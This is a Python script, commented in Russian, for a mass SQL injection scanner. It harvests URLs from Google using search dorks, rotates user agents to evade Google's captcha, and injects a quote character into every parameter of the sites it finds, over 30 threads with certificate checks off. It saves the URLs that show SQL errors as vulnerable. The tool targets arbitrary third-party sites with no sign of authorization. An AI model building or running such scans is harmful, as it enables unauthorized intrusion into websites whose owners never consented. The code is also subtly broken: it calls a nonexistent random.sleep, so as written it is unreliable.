import argparse
import requests
from bs4 import BeautifulSoup
import re
import random
import concurrent.futures
import csv
import os
from urllib.parse import urlparse, parse_qs, urlencode
from urllib3 import disable_warnings, exceptions
disable_warnings(exceptions.InsecureRequestWarning)

try:
    from termcolor import colored
    def green(t): return colored(t, 'green')
    def red(t): return colored(t, 'red')
    def yellow(t): return colored(t, 'yellow')
    def cyan(t): return colored(t, 'cyan')
except ImportError:
    green = red = yellow = cyan = lambda t: t

# Рандомные юзерагенты
USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0 Safari/537.36',
    'Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0',
]

# Ключевые слова, которые 99% говорят о SQL-инъекции
SQL_ERRORS = [
    "sql syntax", "mysql_fetch", "unexpected token", "syntax error", "unclosed quotation",
    "quoted string not properly", "you have an error in your sql", "sqlstate", "ora-01756",
    "pg_query()", "supplied argument is not a valid mysql", "microsoft jet database",
    "odbc driver", "warning: mysql", "valid mysql result", "db2_sql_error", "sqlite3"
]

def get_random_ua():
    return random.choice(USER_AGENTS)

def google_dork_search(dork, pages=10):
    urls = set()
    headers = {'User-Agent': get_random_ua()}
    for page in range(0, pages * 10, 10):
        url = f"https://www.google.com/search?q={requests.utils.quote(dork)}&start={page}&hl=en"
        try:
            r = requests.get(url, headers=headers, timeout=10, verify=False)
            if "Our systems have detected unusual traffic" in r.text:
                print(yellow("[!] Google капча. Меняю UA и жду 5 сек..."))
                headers['User-Agent'] = get_random_ua()
                random.sleep(5)
                continue
            soup = BeautifulSoup(r.text, 'html.parser')
            for a in soup.select('a[href^="/url?q="]'):
                link = a['href']
                match = re.search(r'/url\?q=(.*?)&', link)
                if match:
                    clean = requests.utils.unquote(match.group(1))
                    if clean.startswith('http') and '?' in clean:
                        urls.add(clean.split('&')[0])  # обрезаем мусор после &
        except:
            pass
        random.sleep(random.uniform(1, 3))
    return list(urls)

def is_vulnerable(url):
    parsed = urlparse(url)
    if not parsed.query:
        return None

    params = parse_qs(parsed.query)
    original_headers = {'User-Agent': get_random_ua()}

    try:
        # Оригинальный запрос
        orig_resp = requests.get(url, headers=original_headers, timeout=7, verify=False)
        orig_text = orig_resp.text.lower()
        orig_len = len(orig_resp.content)
    except:
        return None

    # Тестируем каждый параметр с '
    for param in params.keys():
        test_params = params.copy()
        test_params[param] = ["'"]  # только кавычка
        test_query = urlencode(test_params, doseq=True)
        test_url = parsed._replace(query=test_query).geturl()

        try:
            test_resp = requests.get(test_url, headers={'User-Agent': get_random_ua()}, timeout=7, verify=False)
            test_text = test_resp.text.lower()
            test_len = len(test_resp.content)

            # Условие 1: ошибка в тексте
            if any(err in test_text for err in SQL_ERRORS):
                return test_url

            # Условие 2: резкое изменение длины страницы + нет совпадения с оригиналом
            len_diff = abs(test_len - orig_len) / orig_len if orig_len else 0
            if len_diff > 0.3 and test_len != orig_len:
                # Дополнительно проверяем, что в ответе нет фразы "parameter" + что-то нормальное
                if any(word in test_text for word in ["error in your sql", "parameter", "invalid parameter", "query failed"]):
                    return test_url

        except:
            continue
    return None

def main():
    parser = argparse.ArgumentParser(description="SQLiV3 — чистый error-based сканер под твой стиль")
    parser.add_argument('-d', '--dork', help="Dork, например: site:.ua inurl:pages.php?id=")
    parser.add_argument('-p', '--pages', type=int, default=10, help="Сколько страниц гугла парсить (по 10 результатов)")
    parser.add_argument('-o', '--output', default="vuln.txt", help="Файл для сохранения (txt/csv)")
    parser.add_argument('--threads', type=int, default=30, help="Потоков (по умолчанию 30)")
    args = parser.parse_args()

    if not args.dork:
        print(red("[-] Укажи -d 'твой dork'"))
        return

    print(cyan(f"[+] Начинаю поиск по: {args.dork}"))
    urls = google_dork_search(args.dork, args.pages)
    print(green(f"[+] Найдено {len(urls)} URL с параметрами. Запускаю сканер..."))

    vulnerable = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=args.threads) as executor:
        futures = {executor.submit(is_vulnerable, url): url for url in urls}
        for future in concurrent.futures.as_completed(futures):
            result = future.result()
            if result:
                print(red(f"[VULN] {result}"))
                vulnerable.append(result)

    # Сохранение
    if vulnerable:
        if args.output.endswith('.csv'):
            with open(args.output, 'w', newline='', encoding='utf-8') as f:
                writer = csv.writer(f)
                writer.writerow(['Vulnerable URL'])
                for v in vulnerable:
                    writer.writerow([v])
        else:
            with open(args.output, 'w', encoding='utf-8') as f:
                for v in vulnerable:
                    f.write(v + '\n')
        print(green(f"[+] Готово! Найдено {len(vulnerable)} уязвимых → {args.output}"))
    else:
        print(yellow("[+] Уязвимых не найдено за этот заход"))

if __name__ == "__main__":
    main()
